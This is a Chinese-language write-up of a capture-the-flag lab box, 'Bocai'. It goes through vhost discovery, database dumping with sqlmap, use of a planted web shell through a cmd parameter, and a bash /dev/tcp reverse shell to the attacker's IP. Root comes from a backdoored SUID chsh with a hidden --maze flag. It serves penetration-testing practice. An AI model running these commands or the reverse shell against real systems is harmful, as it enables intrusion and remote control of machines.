靶机：Bocai
作者：群主 (QQ: 1045670921)
靶机ID: 772
系统：Linux
难度：Easy
# user
先nmap扫描一下
```
PORT    STATE SERVICE
22/tcp  open  ssh
25/tcp  open  smtp
80/tcp  open  http
110/tcp open  pop3
143/tcp open  imap
```
http的端口先上去检查一下
打开界面，的源代码能够发现一串ifame
```
<iframe id="content" src="[http://h9q3DXVOaJ2rRs5B4A4N.bocai.dsz/](http://h9q3dxvoaj2rrs5b4a4n.bocai.dsz/)" frameborder="0">
```
iframe是跳转到另一个域名
这个是apache服务器的vhost服务
## vhost
apache服务器支持同一个端口接入多个不同的页面，只要给出的域名不一样就行了
所以他就会根据你给出的域名来检索
如果你直接使用ip地址访问的话，就只能够直接访问到默认的页面上面

所以你需要在hackbar里添加一个host值才能够访问到这个页面
![[Pasted image 20261025225120.png]]
也可以直接使用BP进行输入
![[Pasted image 20261025225325.png]]
在这个里面有两个地址
目标指向的是发包的域名
host直接在包内定义
这个是手动定义方法

如果想要自动定义的话，直接启动switchhost更改配置就行了
但是注意，如果你开了代理的话这个不会进入hosts中，必须要直接通过BP的代理
所以这种情况下久只能直接通过BP的代理连接
在kali里面更改hosts的话需要在/etc/hosts的后面直接加入ip和域名就行了
也可以使用hostsman
- 添加或修改映射：`sudo hostsman -i 域名:IP地址`
- 移除映射：`sudo hostsman -r 域名`
- 查看当前所有记录：`hostsman -l`

然后就可以看见后端的几个数据库了
可以不需要大脑一点，直接把数据库拖库了
使用sqlmap
```
sqlmap -u http://h9q3dxvoaj2rrs5b4a4n.bocai.dsz/page.php?id=1  --cookie="PHPSESSID=b21838eccf5f3af61c41826e86b09858" --batch --dbms=mysql --technique=U --threads=4 --flush-session --dump -D bocai_admin
```
然后可以看见一串有趣的代码
![[Pasted image 20261026011711.png]]
If the panel goes down, use the standalone maintenance shell in the web root: http://h9q3DXVOaJ2rRs5B4A4N.bocai.dsz/dnYbOmNcrPCO1P6NNxAB.php - no auth needed, keep this internal. | Fallback shell
直接打开这个网址，但是发现什么都没有
直接GET通过cmd传参，就能执行命令

传入命令grep -E ':0:0:' /etc/passwd
可以看见两个账户
```
root:x:0:0:root:/root:/bin/bash
pwn:$6$lsUZ3.9k1XSB4Je3$4k.P080pHiZuiTYVLpMgWePu2Yjp6mdxcUoMtdXXTcpcHfq8U/zk7dTbuiHmlZwVIwTUTwQU49SWvPTe9ogaO.:0:0::/home/pwn:/bin/bash
```
root账户没有什么好说的，但是这个pwn账户就很可疑
正常情况下所有的账户的密码都是放到/etc/shadow里面取得，/etc/passwd里面一般什么都不放
但是这个把密码的sha512的值直接放了进去，说明这个机器可能已经被别人攻破过了
这个时候把思路其换成应急响应的思路，直接进行哈希值校验寻找到底是哪一个文件被更改过了
```
md5sum /usr/bin/chsh
0d62b4b17b48ee0d76a3865304dea557  /usr/bin/chsh

grep 'usr/bin/chsh' /var/lib/dpkg/info/passwd.md5sums
d44aed0f531a679e89ede8a1ed170d0e  usr/bin/chsh
```
说明文件已经被更改过了
对比一下其他的同样的程序
```
/usr/bin/chfn      70888 字节   SUID root
/usr/bin/chsh      16592 字节   SUID root   ← 只有 16KB！
/usr/bin/gpasswd   88568 字节   SUID root
/usr/bin/passwd   118168 字节   SUID root
```
正常情况下所有的能够提权的程序都是有suid的，所以我们要做的是直接爆破所有的有suid权限的程序然后寻找到底是哪一个程序是后门，也就是相当于找到底是哪一个程序是被认为更改过的
之后可以回连，使用命令
注意，千万千万要urlencode一次
```
bash -c 'bash -i >& /dev/tcp/192.168.70.145/4444 0>&1'
```
- bash -c 执行字符串
- bash -i 启动交互式 bash
- /dev/tcp/host/port 是 bash 特殊路径，打开 TCP socket；
- 0>&1 是把标准输入也接到刚才建立的那个连接上
启动以后就可以连接了
![[Pasted image 20261026151045.png]]
# root
使用命令
```
dpkg -v
```
能够查看源文件的hash值是不是发生了变化
查看后发现/user/bin/chsh的值发生了变化
说明这个chsh可能是后门
![[Pasted image 20261026151214.png]]
经过确定，这个chsh是root权限
直接使用strings能够查看这个chsh里面有什么字符串
然后通过这些字符串可以看出来这个使用了什么参数
![[Pasted image 20261026151332.png]]
这里面写了几个--开头的参数，说明可能是使用方式
直接使用help查看，发现存在隐藏参数maze
带上--maze参数使用后就变成了root权限
